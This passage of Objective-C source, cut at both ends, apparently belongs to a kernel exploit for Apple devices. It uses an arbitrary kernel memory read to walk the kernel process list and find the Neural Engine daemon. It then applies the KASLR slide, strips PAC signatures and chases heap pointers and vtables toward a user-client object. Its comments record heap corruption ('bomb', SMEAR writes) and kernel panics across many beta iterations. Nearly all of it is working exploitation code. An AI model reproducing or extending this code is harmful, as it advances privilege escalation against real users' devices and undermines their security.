            [self emit:@"ROUTE-B userspace proc_listallpids FAILED"];
        }
    }

    // p_pid offset histogram: pidHist[o] counts entries whose int32 at
    // byte offset o*4 falls in [2, 4096]. Indexed by off/4 within 0..0x800
    // (514 slots); the step-8 qword scan fills both halves.
    NSUInteger pidHist[514];
    memset(pidHist, 0, sizeof(pidHist));
    uint32_t pidSample[514];
    memset(pidSample, 0, sizeof(pidSample));
    NSUInteger procCount = 0, nameHits = 0, anedNameOffset = 0;
    uint64_t anedProc = 0;
    NSUInteger nameOffHist[17] = {0};

    // beta82: FAST name walk. beta70 proved p_comm at +0x558 (16 chars
    // chunked at 0x558/0x560/0x568/0x570) and "aned" is exactly 4 chars,
    // so the name's first qword always carries it in the low int32 at
    // +0x558. 2 reads per proc (the two comm qwords) + 1 next-pointer
    // read, instead of the 257-read 0x00..0x800 window -- at the observed
    // ~160 us/read the old scan alone burned 10+ s and the ~26 s fuse
    // fired mid-walk (panics 173806/174409). The window scan below stays
    // as a MISS-only fallback for its pid-histogram forensics.
    while (entry && entry != head && procCount < 4096) {
        uint64_t w558 = 0, w560 = 0;
        [self routeBReadQword:entry + kRouteBProcCommOff value:&w558];
        [self routeBReadQword:entry + kRouteBProcCommOff + 8 value:&w560];
        const uint64_t commWords[2] = { w558, w560 };
        BOOL anedHere = NO;
        for (int half = 0; half < 4 && !anedHere; half += 1) {
            uint32_t chunk = (half & 1)
                ? (uint32_t)(commWords[half >> 1] >> 32)
                : (uint32_t)commWords[half >> 1];
            if (chunk == kRouteBAnedWord) {
                anedProc = entry;
                anedNameOffset = kRouteBProcCommOff + (size_t)(half >> 1) * 8;
                anedHere = YES;
            }
        }
        // One name line per proc (first 8 chars; forensics).
        {
            uint8_t b[8];
            for (int i = 0; i < 8; i += 1) {
                uint64_t word = commWords[i >> 3];
                b[i] = (uint8_t)(word >> (8 * (i & 7)));
            }
            NSMutableString *line = [NSMutableString string];
            for (int i = 0; i < 8; i += 1) {
                if (b[i] >= 0x20 && b[i] < 0x7f)
                    [line appendFormat:@"%c", (char)b[i]];
            }
            [self emit:[NSString stringWithFormat:
                @"ROUTE-B %@ fast proc#%lu \"%@\"%@",
                tag, (unsigned long)procCount, line,
                anedHere ? @" <== ANED" : @""]];
        }
        if (anedProc) break;
        uint64_t next = [self routeBNextProc:entry head:head tag:tag];
        if (!next) break;
        entry = next;
        procCount += 1;
        if ((procCount & 15) == 0) {
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ fast progress procs=%lu entry=%@", tag,
                (unsigned long)procCount, KRWHex64(entry)]];
        }
    }
    if (anedProc) {
        [self routeBCrumb:[NSString stringWithFormat:
            @"ROUTE-B %@ ANED (fast) proc=%@ after %lu procs",
            tag, KRWHex64(anedProc), (unsigned long)procCount]];
    }

    // MISS fallback: the legacy 0x00..0x800 window scan (pid histogram +
    // printable-chunk forensics). Only runs when the fast walk missed.
    while (!anedProc && entry && entry != head && procCount < 4096) {
        BOOL anedHere = NO;
        NSUInteger procsNameHits = 0;
        for (NSUInteger off = 0; off <= 0x800; off += 8) {
            uint64_t word = 0;
            if (![self routeBReadQword:entry + off value:&word]) continue;
            uint32_t lo = (uint32_t)word;
            uint32_t hi = (uint32_t)(word >> 32);
            uint8_t b[4];
            BOOL printable = NO;
            if ((lo & 0xff) >= 0x20 && (lo & 0xff) < 0x7f &&
                ((lo >> 8) & 0xff) >= 0x20 && ((lo >> 8) & 0xff) < 0x7f &&
                ((lo >> 16) & 0xff) >= 0x20 && ((lo >> 16) & 0xff) < 0x7f &&
                ((lo >> 24) & 0xff) >= 0x20 && ((lo >> 24) & 0xff) < 0x7f) {
                printable = YES;
                b[0] = lo & 0xff; b[1] = (lo >> 8) & 0xff;
                b[2] = (lo >> 16) & 0xff; b[3] = (lo >> 24) & 0xff;
            } else if ((hi & 0xff) >= 0x20 && (hi & 0xff) < 0x7f &&
                ((hi >> 8) & 0xff) >= 0x20 && ((hi >> 8) & 0xff) < 0x7f &&
                ((hi >> 16) & 0xff) >= 0x20 && ((hi >> 16) & 0xff) < 0x7f &&
                ((hi >> 24) & 0xff) >= 0x20 && ((hi >> 24) & 0xff) < 0x7f) {
                printable = YES;
                b[0] = hi & 0xff; b[1] = (hi >> 8) & 0xff;
                b[2] = (hi >> 16) & 0xff; b[3] = (hi >> 24) & 0xff;
            }
            if (lo >= 2 && lo <= 4096 && off / 4 < 514) {
                if (!pidSample[off / 4]) pidSample[off / 4] = lo;
                pidHist[off / 4] += 1;
            }
            if (hi >= 2 && hi <= 4096 && off / 4 + 1 < 514) {
                if (!pidSample[off / 4 + 1]) pidSample[off / 4 + 1] = hi;
                pidHist[off / 4 + 1] += 1;
            }
            if (!printable) continue;
            if (lo == kRouteBAnedWord) { /* aned latch below uses lo */ }
            nameHits += 1;
            procsNameHits += 1;
            nameOffHist[off / 8] += 1;
            if (lo == kRouteBAnedWord || hi == kRouteBAnedWord) {
                anedProc = entry;
                anedNameOffset = off;
                anedHere = YES;
            }
            if (procsNameHits <= 3) {
                [self emit:[NSString stringWithFormat:
                    @"ROUTE-B %@ name proc#%lu +0x%02zx \"%c%c%c%c\" %@",
                    tag, (unsigned long)procCount, off,
                    b[0], b[1], b[2], b[3],
                    anedHere ? @" <== ANED" : @""]];
            }
            if (anedHere) break;
        }
        if (anedProc) break;
        uint64_t next = [self routeBNextProc:entry head:head tag:tag];
        if (!next) break;
        entry = next;
        procCount += 1;
        if ((procCount & 31) == 0) {
            [self emit:[NSString stringWithFormat:
                @"ROUTE-B %@ progress procs=%lu nameHits=%lu", tag,
                (unsigned long)procCount, (unsigned long)nameHits]];
        }
    }

    // 1b. Report the pid histogram: the p_pid offset is the one whose
    //     count approaches the proc count. Top 6 slots by count.
    {
        NSUInteger bestOff = 0, bestCount = 0;
        for (NSUInteger i = 0; i < 514; i += 1) {
            if (pidHist[i] > bestCount) { bestCount = pidHist[i]; bestOff = i; }
        }
        NSMutableString *top = [NSMutableString string];
        for (NSUInteger pass = 0; pass < 6; pass += 1) {
            NSUInteger pick = 0, pickCount = 0;
            for (NSUInteger i = 0; i < 514; i += 1) {
                if (pidHist[i] > pickCount) { pick = i; pickCount = pidHist[i]; }
            }
            if (!pickCount) break;
            uint32_t sample = pidSample[pick];
            pidSample[pick] = 0;   // mark reported
            pidHist[pick] = 0;
            [top appendFormat:@"%@0x%03zx:%lu(s=%u)",
                top.length ? @" " : @"", pick * 4,
                (unsigned long)pickCount, (unsigned)sample];
        }
        [self emit:[NSString stringWithFormat:@"ROUTE-B %@ pidHist top: %@",
            tag, top.length ? top : @"(none)"]];

        // 1c. Second walk: latch the proc whose p_pid matches a userspace
        //     ane pid at the best offset (either half).
        if (bestCount && anedPids.count) {
            NSUInteger pidOff = bestOff * 4;
            [self emit:[NSString stringWithFormat:
                @"ROUTE-B %@ pid-match at +0x%03zx (count=%lu, %lu ane pids)",
                tag, pidOff, (unsigned long)bestCount,
                (unsigned long)anedPids.count]];
            entry = [self routeBReadStrip:head + kRouteBProcListOff];
            NSUInteger matched = 0;
            while (entry && entry != head && matched < 4096) {
                uint64_t word = 0;
                if ([self routeBReadQword:entry + pidOff value:&word]) {
                    uint32_t lo = (uint32_t)word;
                    uint32_t hi = (uint32_t)(word >> 32);
                    for (NSNumber *pid in anedPids) {
                        if (lo == (uint32_t)pid.unsignedIntValue ||
                            hi == (uint32_t)pid.unsignedIntValue) {
                            anedProc = entry;
                            anedNameOffset = pidOff;
                            [self emit:[NSString stringWithFormat:
                                @"ROUTE-B %@ ANED proc=%@ pid=%@ at +0x%03zx",
                                tag, KRWHex64(anedProc), pid,
                                (unsigned long)pidOff]];
                            break;
                        }
                    }
                }
                if (anedProc) break;
                uint64_t next = [self routeBNextProc:entry head:head tag:tag];
                if (!next) break;
                entry = next;
                matched += 1;
            }
            if (!anedProc) {
                [self emit:[NSString stringWithFormat:
                    @"ROUTE-B %@ pid-match MISS (%lu procs)", tag,
                    (unsigned long)matched]];
            }
        }
    }
    if (anedProc) {
        [self emit:[NSString stringWithFormat:
            @"ROUTE-B %@ ANED proc=%@ after %lu procs, name at +0x%02zx",
            tag, KRWHex64(anedProc), (unsigned long)procCount,
            anedNameOffset]];
    } else {
        [self emit:[NSString stringWithFormat:
            @"ROUTE-B %@ name-scan MISS after %lu procs (%lu name hits)",
            tag, (unsigned long)procCount, (unsigned long)nameHits]];
    }
    NSMutableString *hist = [NSMutableString string];
    for (NSUInteger i = 0; i <= 16; i += 1)
        if (nameOffHist[i])
            [hist appendFormat:@"%@0x%02zx:%lu",
                hist.length ? @" " : @"", i * 8,
                (unsigned long)nameOffHist[i]];
    [self emit:[NSString stringWithFormat:@"ROUTE-B %@ nameOffHist %@",
        tag, hist.length ? hist : @"(none)"]];

    uint64_t uc = 0;

    // beta84: ROUTE A -- SMEAR-window pointer chase. Panic 182716 proved
    // the blind +-8MB heap sweep is a fuse bomb (every 8-byte read is a
    // chance to stall the carrier on a freed size-0 zone object). The ANE
    // program engine's redirect scratch at slide+0xb887300..0xb887a00 is
    // LIVE IMAGE MEMORY and holds live pointers to the engine structures
    // (node list, bind table, container -- kext-trace-session23 round 3).
    // Read the window, classify every heap-plausible qword target by its
    // first 0x40 bytes: vtable-zone hit -> resource/uc/hints; table shape
    // (slots@+0 plausible + small mask@+8) -> container. All targeted,
    // ~600 reads.
    uint64_t chaseSlots = 0, chaseMask = 0, chaseContainerObj = 0;
    NSMutableArray<NSNumber *> *chaseResources = [NSMutableArray array];
    if (anedProc) {
        // LINK VAs (+slide at runtime) -- beta84 shipped slide+0xb887300
        // (missing the 0xfffffe00 high bits) and chased userspace garbage.
        // beta86: widened to 0xb887000..0xb889000 -- the default (no
        // SMEAR steering) bake target is base+0x1000 = 0xb888300, OUTSIDE
        // the old 0xb887300..0xb887a00 read; beta85 found zero non-zero
        // qwords in the old span and read-fail vs zero were indistinguishable.
        const uint64_t winLo = self.slide + 0xfffffe000b887000ULL;
        const uint64_t winHi = self.slide + 0xfffffe000b889000ULL;
        [self routeBCrumb:[NSString stringWithFormat:
            @"ROUTE-B %@ window chase start win=%@..%@", tag,
            KRWHex64(winLo), KRWHex64(winHi)]];
        NSMutableSet<NSNumber *> *seen = [NSMutableSet set];
        NSMutableArray<NSNumber *> *targets = [NSMutableArray array];
        NSUInteger winFails = 0;
        for (size_t off = 0; off < 0x2000; off += 8) {
            // beta118: skip the decoded-empty middle (win dumps show
            // nothing non-zero in 0x1600..0x1fc0): 320 fewer reads.
            if (off >= 0x1600 && off < 0x1fc0) continue;
            uint64_t word = 0;
            if (![self routeBReadQword:winLo + off value:&word]) {
                winFails += 1;
                continue;
            }
            if (!word) continue;
            [self emit:[NSString stringWithFormat:
                @"ROUTE-B %@ win +0x%03zx=%@", tag, off, KRWHex64(word)]];
            // beta149: collect the win+0x10xx record-field objects.
            RouteBCollectRecVal3(word);
            // beta151: the field-2 objects (0x1010, 0x1038, 0x1060, ...).
            if (off >= 0x1010 && off <= 0x1510 && ((off - 0x1010) % 0x28) == 0)
                RouteBCollectRecVal5(word);
            // beta152: the field-4 objects (0x1020, 0x1048, 0x1070, ...).
            if (off >= 0x1020 && off <= 0x1520 && ((off - 0x1020) % 0x28) == 0)
                RouteBCollectRecVal6(word);
            // beta153: the +8 objects (0xb78, 0x1008, 0x1030, 0x1058, ...
            // -- the 0xfe0037/0xfe0055 band).
            if ((off == 0xb78 || (off >= 0x1008 && off <= 0x1538 &&
                ((off - 0x1008) % 0x28) == 0)))
                RouteBCollectRecVal7(word);
            // beta154: ALL win+0x1000-0x1538 plausible heap objects
            // (any field, any band).
            if (off >= 0x1000 && off <= 0x1538)
                RouteBCollectRecVal8(word);
            // beta155: ALL plausible heap objects in the whole window.
            RouteBCollectWinAll(word);
            // beta157: the win+0x1528/0x1530/0x1538 tail objects.
            if (off >= 0x1528 && off <= 0x1538)
                RouteBCollectWinTail(word);
            uint64_t t = RouteBStripPAC(word);
            if (!RouteBPointerPlausible(t)) continue;
            // Skip pointers landing back in the image (window neighbourhood).
            if (t >= winLo - (1ULL << 20) && t <= winHi + (1ULL << 20)) continue;
            NSNumber *key = @(t);
            if ([seen containsObject:key]) continue;
            [seen addObject:key];
            [targets addObject:key];
            // beta145: collect the window-chase band objects.
            RouteBCollectWinBand(t);
        }
        [self routeBCrumb:[NSString stringWithFormat:
            @"ROUTE-B %@ window chase %lu targets (%lu read-fails)", tag,
            (unsigned long)targets.count, (unsigned long)winFails]];
        // beta96: THE REAL VTABLES. Kernelcache RE (offline, capstone):
        // beta118: BLOCK GATED OFF (decoded; harvest=271 constant; 288
        // reads in the bomb zone). Re-enable for a forensic pass.
        static const BOOL kRouteBVTregBlock = NO;
        //   - ctor @0x8d7dfcc builds ANEClientHintsUserClient's MetaClass
        //     at gMetaClass 0xb7cc5e8 (name string @0x7453b4a confirmed)
        //     and stores signed vtables 0x8024160 / 0x80247e0;
        //   - the region 0x8024000+ holds fileoff-encoded code pointers
        //     (0x041b7bb4 == fileoff of link 0xb1bbbb4 == beta93's hop
        //     targets) plus the gMetaClass ref 0x47c85e8 -> vm 0xb7cc5e8;
        //   - 0xb700200 is the runtime-filled MetaClass/vtable instance
        //     region (all zeros in the file).
        //   The task scan checked vtables 0x8024208/0x8023c18 -- WRONG
        //   heads, which is why the 2-hop dive missed. Dump the runtime
        //   state of all three regions and harvest TEXT_EXEC pointers.
        // (beta118: the bare '{' that opened this block was replaced by
        // the kRouteBVTregBlock gate above.)
        if (kRouteBVTregBlock) {
            uint64_t vtLo = self.slide + 0xfffffe0008024000ULL;
            uint64_t vtHi = vtLo + 0x900;
            NSUInteger vtHarvest = 0;
            for (uint64_t a = vtLo; a < vtHi; a += 8) {
                uint64_t w = 0;
                if (![self routeBReadQword:a value:&w]) continue;
                if (!w) continue;
                // beta117: raw vtreg emit removed (region decoded in
                // beta96; harvest=271 every boot).
                uint64_t s = RouteBStripPAC(w);
                if (s >= self.slide + 0xfffffe0008468000ULL &&
                    s < self.slide + 0xfffffe000b39c000ULL) {
                    vtHarvest += 1;
                    if (vtHarvest <= 64)
                        [self emit:[NSString stringWithFormat:
                            @"ROUTE-B %@ VT head? +%03zx -> %@", tag,
                            (size_t)(a - vtLo), KRWHex64(s)]];
                }
            }
            // MetaClass instances: ANEClientHintsUserClient @0xb7cc5e8,
            // ANEClientHints @0xb7cc5c0, instance region @0xb700200.
            for (uint64_t g = 0; g < 3; g += 1) {
                uint64_t mc = self.slide + (g == 0 ? 0xfffffe000b7cc5e8ULL :
                                        g == 1 ? 0xfffffe000b7cc5c0ULL :
                                                 0xfffffe000b700200ULL);
                for (size_t off = 0; off < 0x40; off += 8) {
                    uint64_t w = 0;
                    [self routeBReadQword:mc + off value:&w];
                    if (w)
                        [self emit:[NSString stringWithFormat:
                            @"ROUTE-B %@ meta[%lu] +0x%02zx=%@", tag, g, off,
                            KRWHex64(w)]];
                }
            }
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ vtreg done harvest=%lu", tag,
                (unsigned long)vtHarvest]];
        }
        // beta95: the bake-target records. win+0x1000.. holds 0x28-stride
        // records {heapObj(0xfe240c1b..), winSelf, metaPtr(0xfe1e40..),
        // counter, PAC(slotObj @0xfe0047ea..)}. The smeared slot (win+0x258)
        // reads ZERO in the beta94 boot -- the bomb may be unarmed or the
        // slot moved. Chase the record's field 4 (slot-band object) and
        // field 2 (meta pointer): dump +0..0x38 + vtable/name check each.
        for (size_t off = 0x1000; off <= 0x1600; off += 0x28) {
            // beta121: crumb every 8 records -- the rec-chase block had
            // no crumb and chain-0302xx froze right here (+2 ms after
            // window chase, between the window-chase and rec-chase-done
            // crumbs).
            if (((off - 0x1000) / 0x28) % 8 == 0)
                [self routeBCrumb:[NSString stringWithFormat:
                    @"ROUTE-B %@ rec-chase +0x%03zx", tag, off]];
            // beta135: first 8 records only (meta/slot + RECFIELD).
            // beta95 decoded the record format; chain-0501/0512 captured
            // the RECFIELD evidence (heapObj = 0x60-stride C structs with
            // list pointers). 31x less exposure in the bomb zone.
            if ((off - 0x1000) / 0x28 >= 8) continue;
            uint64_t meta = 0, slotObj = 0;
            [self routeBReadQword:winLo + off + 0x10 value:&meta];
            [self routeBReadQword:winLo + off + 0x20 value:&slotObj];
            uint64_t metaS = RouteBStripPAC(meta);
            uint64_t slotS = RouteBStripPAC(slotObj);
            if (!RouteBPointerPlausible(metaS) || !RouteBPointerPlausible(slotS))
                continue;
            [self emit:[NSString stringWithFormat:
                @"ROUTE-B %@ rec +0x%03zx meta=%@ slot=%@", tag, off,
                KRWHex64(metaS), KRWHex64(slotS)]];
            for (NSUInteger i = 0; i < 2; i += 1) {
                uint64_t obj = i ? slotS : metaS;
                for (size_t j = 0; j < 8; j += 1) {
                    uint64_t hw = 0;
                    [self routeBReadQword:obj + j * 8 value:&hw];
                    if (hw)
                        [self emit:[NSString stringWithFormat:
                            @"ROUTE-B %@ rec[%lu] +%02zx=%@", tag,
                            (unsigned long)i, j * 8, KRWHex64(hw)]];
                }
                // beta121: checkANEObject REMOVED (records decoded in
                // beta95; zero uc yield; 78 isa walks of reads+malloc in
                // the bomb zone).
            }
            // beta133: fields 0 and 3 of the record (heapObj @+0x00, raw
            // heap @+0x18) were NEVER chased -- rec-chase only did meta
            // (+0x10) and slotObj (+0x20). heapObj is the kext's own
            // registration object for the ANE program; the
            // OSValueObject<ANEProgramResource*> is most plausibly
            // reachable from it. vptr-classify + dump each.
            for (size_t j = 0; j <= 0x18; j += 0x18) {
                uint64_t raw = 0;
                [self routeBReadQword:winLo + off + j value:&raw];
                uint64_t t = RouteBStripPAC(raw);
                if (!RouteBPointerPlausible(t)) continue;
                uint64_t band = (t >> 32) & 0xffff;
                if (band < 0xfd00 || band > 0xfeff) continue;
                uint64_t vptr = 0;
                [self routeBReadQword:t value:&vptr];
                uint64_t vs = RouteBStripPAC(vptr);
                const char *cls = "?";
                if (vs >= self.slide + 0xfffffe0008468000ULL &&
                    vs < self.slide + 0xfffffe000b39c000ULL) cls = "TEXT";
                else if ((vs >> 32) >= 0xfd00 && (vs >> 32) <= 0xfeff)
                    cls = "HEAP";
                // beta140: collect the j=0 (heapObj) targets for the
                // zone sweep below.
                if (j == 0 && gRouteBHeapN < 8)
                    gRouteBHeapObjs[gRouteBHeapN++] = t;
                [self emit:[NSString stringWithFormat:
                    @"ROUTE-B %@ RECFIELD rec=+0x%03zx f=%02zx obj=%@ "
                    "vptr=%@ cls=%s", tag, off, j, KRWHex64(t),
                    KRWHex64(vptr), cls]];
                for (size_t k = 1; k < 7; k += 1) {
                    uint64_t cw = 0;
                    [self routeBReadQword:t + k * 8 value:&cw];
                    // beta150: collect the heapObj next/prev objects.
                    RouteBCollectRecVal4(cw);
                    if (cw)
                        [self emit:[NSString stringWithFormat:
                            @"ROUTE-B %@ RECQ rec=+0x%03zx f=%02zx +%02zx=%@",
                            tag, off, j, k * 8, KRWHex64(cw)]];
                }
            }
        }
        [self routeBCrumb:[NSString stringWithFormat:
            @"ROUTE-B %@ rec-chase done uc=%@", tag,
            uc ? KRWHex64(uc) : @"(none)"]];
        NSUInteger classified = 0;
        for (NSNumber *tn in targets) {
            // beta90: 64 -> 300. The beta89 run hit the cap before the
            // win+0x1d10 array entries (~100 objects, 0x40-aligned, one
            // 2MB region at 0xfe240c1d8xxx -- the most resource-like family
            // in the dump) were ever classified.
            if (classified >= 300) break;
            classified += 1;
            uint64_t t = tn.unsignedLongLongValue;
            uint64_t w[9];
            memset(w, 0, sizeof(w));
            BOOL bad = NO;
            // beta136: shape check reads ONLY w[0]/w[1] (2 reads instead
            // of 9 -- 300 targets x 7 = 2.1k reads saved; the 9-word dump
            // is cosmetic and only fires for shaped/vtable targets or the
            // first 8 for forensics).
            for (int i = 0; i < 2; i += 1) {
                if (![self routeBReadQword:t + (uint64_t)i * 8
                                    value:&w[i]]) {
                    bad = YES;
                    break;
                }
            }
            if (bad) continue;
            uint64_t s0 = RouteBStripPAC(w[0]);
            uint64_t slotsE = RouteBStripPAC(w[0]);
            uint64_t maskE = w[1] & 0xffffffffULL;
            static NSUInteger sProbeBudgetE = 8;
            BOOL shapedE = !chaseSlots && sProbeBudgetE > 0 && maskE > 0 &&
                           maskE < 0x100000 &&
                           RouteBPointerPlausible(slotsE);
            BOOL vtabledE = s0 >= self.slide + 0x801f000 &&
                            s0 <= self.slide + 0x8026000;
            if (shapedE || vtabledE || classified <= 8) {
                for (int i = 2; i < 9; i += 1)
                    [self routeBReadQword:t + (uint64_t)i * 8 value:&w[i]];
                NSMutableString *dump = [NSMutableString string];
                for (int i = 0; i < 9; i += 1)
                    [dump appendFormat:@" +%02zx=%@", (size_t)i * 8,
                        KRWHex64(w[i])];
                [self emit:[NSString stringWithFormat:
                    @"ROUTE-B %@ chase[%lu] obj=%@%s%@", tag,
                    (unsigned long)classified, KRWHex64(t), "", dump]];
            }
            if (s0 >= self.slide + 0x801f000 && s0 <= self.slide + 0x8026000) {
                if (RouteBVtableHit(w[0], kRouteBVtableResource, self.slide)) {
                    [chaseResources addObject:tn];
                    [self emit:[NSString stringWithFormat:
                        @"ROUTE-B %@ chase[%lu] RESOURCE %@", tag,
                        (unsigned long)classified, KRWHex64(t)]];
                } else if (RouteBVtableHit(w[0], kRouteBVtableHintsUC,
                                               self.slide) ||
                           RouteBVtableHit(w[0], kRouteBVtableHints,
                                           self.slide) ||
                           s0 == self.slide + 0x80241f8ULL ||
                           s0 == self.slide + 0x8023c08ULL ||
                           s0 == self.slide + 0x801f318ULL) {
                    if (!uc) uc = t;
                    [self emit:[NSString stringWithFormat:
                        @"ROUTE-B %@ chase[%lu] UC/HINTS %@", tag,
                        (unsigned long)classified, KRWHex64(t)]];
                }
            }
            // Container shape: plausible slots array + small mask, then
            // PROBE it (beta88: beta86/87 both committed to shape-only
            // misclassifications -- mask=0x30004 with an image-band slots
            // array, then mask=1 with two unaligned slot values that all
            // BAIL-SLOT'd, and the bad container swallowed the task-scan
            // fallback). Probe: 2+ plausible+aligned nodes in the first 32
            // slots, else keep classifying.
            uint64_t slots0 = slotsE;
            uint64_t mask0 = maskE;
            // beta134/136: PROBE BUDGET 8 (the container commits at
            // chase[1] on every clean boot; failed probes are 32 reads
            // each).
            if (shapedE) {
                sProbeBudgetE -= 1;
                // beta89: dump every node the probe sees (offset+value) --
                // beta88 only counted, and the good nodes live past mask=1.
                NSUInteger goodNodes = 0;
                for (uint64_t pslot = 0; pslot < 32; pslot += 1) {
                    uint64_t pn =
                        [self routeBReadStrip:slots0 + pslot * 8];
                    if (!pn) continue;
                    if (RouteBPointerPlausible(pn)) {
                        goodNodes += 1;
                        [self emit:[NSString stringWithFormat:
                            @"ROUTE-B %@ probe node slot=%llu -> %@", tag,
                            (unsigned long long)pslot, KRWHex64(pn)]];
                        // beta156: collect the slot objects.
                        RouteBCollectNodeObjs(pn);
                    } else if (goodNodes + (32 - pslot) >= 2) {
                        // log implausible ones too while still in reach
                        [self emit:[NSString stringWithFormat:
                            @"ROUTE-B %@ probe BAD slot=%llu -> %@", tag,
                            (unsigned long long)pslot, KRWHex64(pn)]];
                    }
                }
                [self emit:[NSString stringWithFormat:
                    @"ROUTE-B %@ chase[%lu] container probe obj=%@ "
                    "slots=%@ mask=%llu goodNodes=%lu", tag,
                    (unsigned long)classified, KRWHex64(t),
                    KRWHex64(slots0), (unsigned long long)mask0,
                    (unsigned long)goodNodes]];
                if (goodNodes >= 2) {
                    chaseSlots = slots0;
                    chaseMask = mask0;
                    chaseContainerObj = t;
                    [self routeBCrumb:[NSString stringWithFormat:
                        @"ROUTE-B %@ chase[%lu] CONTAINER obj=%@ slots=%@ "
                        "mask=%llu", tag, (unsigned long)classified,
                        KRWHex64(t), KRWHex64(slots0),
                        (unsigned long long)mask0]];
                    // beta118: BREAK. The container commits at chase[1]
                    // EVERY boot; the other ~299 targets are 6 reads +
                    // emits each of proven zero-yield (res=0, uc=(none)
                    // in every run) and the chase loop is the biggest
                    // crumb-less stretch in the bomb zone (chain-022826
                    // froze at chase[134], 11 ms after window touch).
                    break;
                }
            }
        }
        // beta90: region histogram of the targets (2MB buckets) -- the
        // resource-like families show up as dense buckets.
        {
            NSMutableDictionary<NSString *, NSNumber *> *hist =
                [NSMutableDictionary dictionary];
            for (NSNumber *tn in targets) {
                NSString *bucket = [NSString stringWithFormat:@"0x%llx",
                    (unsigned long long)(tn.unsignedLongLongValue >> 21)];
                hist[bucket] = @(hist[bucket].unsignedLongValue + 1);
            }
            NSArray<NSString *> *keys =
                [hist keysSortedByValueUsingComparator:^NSComparisonResult(
                    NSNumber *a, NSNumber *b) {
                    return [b compare:a];
                }];
            NSMutableString *top = [NSMutableString string];
            for (NSUInteger i = 0; i < keys.count && i < 8; i += 1) {
                [top appendFormat:@"%@ %@x%lu", i ? @" " : @"", keys[i],
                    (unsigned long)hist[keys[i]].unsignedLongValue];
            }
            [self emit:[NSString stringWithFormat:
            @"                ROUTE-B %@ chase regions (2MB): %@", tag, top]];
        }
        // beta91: ONE MORE HOP. The beta90 dump decoded the table layers:
        //   - the slots array (chaseSlots) holds PAC-signed pointers into
        //     the 0xfe0047e... region (in-object offsets, not headers);
        //   - the 0xfe240c1d... record family (stride 0x20) is
        //     {PAC(slots), counter, PAC(value @ 0xfe00443-446 region), 0,
        //      PAC(slots), ...} -- registration entries for that table.
        // Dump the slot targets and the record value pointers, vtable/name
        // check each. ~1500 reads.
        if (chaseSlots) {
            // beta116: hopSeen NSMutableSet -> C array. The hop block is
            // the freeze zone (beta110 died at hop[30], beta115 between
            // the CONTAINER and hops-done crumbs) and its addObject is a
            // MALLOC in the middle of that zone -- if the bomb's SMEAR
            // write corrupted a heap zone, the next malloc hangs. No
            // malloc in the hop block now.
            uint64_t hopSeenArr[256];
            NSUInteger hopSeenN = 0;
            NSUInteger hopDumped = 0;
            // beta92: RELAXED hop gate. beta91's hops dumped nothing --
            // every slot target and record value is an INTERIOR pointer
            // (mod 8 == 4 / odd offsets), and RouteBPointerPlausible's
            // alignment gate skipped them silently. Accept any canonical
            // kernel VA in the fd00..feff band; the 8-byte reads at obj+4
            // stay inside a zone object except near its tail (bounded:
            // <=72 targets).
            for (uint64_t hslot = 0; hslot < 64; hslot += 1) {
                uint64_t raw = 0;
                if (![self routeBReadQword:chaseSlots + hslot * 8
                                    value:&raw]) continue;
                uint64_t t = RouteBStripPAC(raw);
                if (!RouteBIsKernelVA(t)) continue;
                uint64_t hband = (t >> 32) & 0xffff;
                if (hband < 0xfd00 || hband > 0xfeff) continue;
                int hopDup = 0;
                for (NSUInteger i = 0; i < hopSeenN; i += 1)
                    if (hopSeenArr[i] == t) { hopDup = 1; break; }
                if (hopDup) continue;
                if (hopSeenN < 256) hopSeenArr[hopSeenN] = t, hopSeenN += 1;
                if (hopDumped >= 40) break;
                hopDumped += 1;
                // beta116: crumb every 4 hops (the block had NO crumb --
                // both freeze lands were inside it).
                if ((hopDumped & 3) == 0)
                    [self routeBCrumb:[NSString stringWithFormat:
                        @"ROUTE-B %@ hop-slot progress %lu", tag,
                        (unsigned long)hopDumped]];
                [self emit:[NSString stringWithFormat:
                    @"ROUTE-B %@ hop-slot[%llu]=%@", tag,
                    (unsigned long long)hslot, KRWHex64(t)]];
                // beta135: raw content dump REMOVED again (beta110 proved
                // it: the hop-target reads are the freeze zone; the string
                // heap evidence is on media -- chain-0250 "3NVMController",
                // code words elsewhere). 576 reads saved.
                // beta117: hop checkANEObject REMOVED (beta92: 68 hops,
                // zero names -- proven exhausted; the isa walks are
                // reads+malloc in the bomb zone).
            }
            // 2. record-family value pointers: any target whose +0 strips
            //    to chaseSlots is a record; its +0x10 is the value.
            for (NSNumber *tn in targets) {
                if (hopDumped >= 72) break;
                uint64_t t = tn.unsignedLongLongValue;
                uint64_t w0 = 0, w10 = 0;
                [self routeBReadQword:t value:&w0];
                [self routeBReadQword:t + 0x10 value:&w10];
                if (RouteBStripPAC(w0) != chaseSlots) continue;
                uint64_t val = RouteBStripPAC(w10);
                if (!RouteBIsKernelVA(val)) continue;
                uint64_t vband = (val >> 32) & 0xffff;
                if (vband < 0xfd00 || vband > 0xfeff) continue;
                int hopDup2 = 0;
                for (NSUInteger i = 0; i < hopSeenN; i += 1)
                    if (hopSeenArr[i] == val) { hopDup2 = 1; break; }
                if (hopDup2) continue;
                if (hopSeenN < 256) hopSeenArr[hopSeenN] = val, hopSeenN += 1;
                hopDumped += 1;
                if ((hopDumped & 3) == 0)
                    [self routeBCrumb:[NSString stringWithFormat:
                        @"ROUTE-B %@ hop-val progress %lu", tag,
                        (unsigned long)hopDumped]];
                [self emit:[NSString stringWithFormat:
                    @"ROUTE-B %@ hop-val[%lu] rec=%@ val=%@", tag,
                    (unsigned long)hopDumped, KRWHex64(t),
                    KRWHex64(val)]];
                // beta135: content dump REMOVED (same as above).
                // beta117: checkANEObject removed (same as above).
            }
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ hops done dumped=%lu uc=%@", tag,
                (unsigned long)hopDumped, uc ? KRWHex64(uc) : @"(none)"]];
        }
        // beta90: dump the object shared via +0x08 by the target family
        // (beta89: every 0xfe1d3df1xxx target had +08 = one constant
        // object) and the slots table neighbourhood -- the table's
        // structural anchors. Derived dynamically, not hardcoded.
        // beta117: GATED OFF -- fully decoded in beta89-98 (engine global
        // state, mcname confirmed, zero uc hits) and ~400 reads + a
        // checkANEObject isa walk sit in the bomb zone; chain-022021
        // froze right after hops-done, i.e. HERE. Re-enable with
        // kRouteBSharedBlock = YES for a forensic pass.
        static const BOOL kRouteBSharedBlock = NO;
        if (kRouteBSharedBlock) {
            uint64_t sharedObj = 0;
            for (NSNumber *tn in targets) {
                uint64_t t = tn.unsignedLongLongValue;
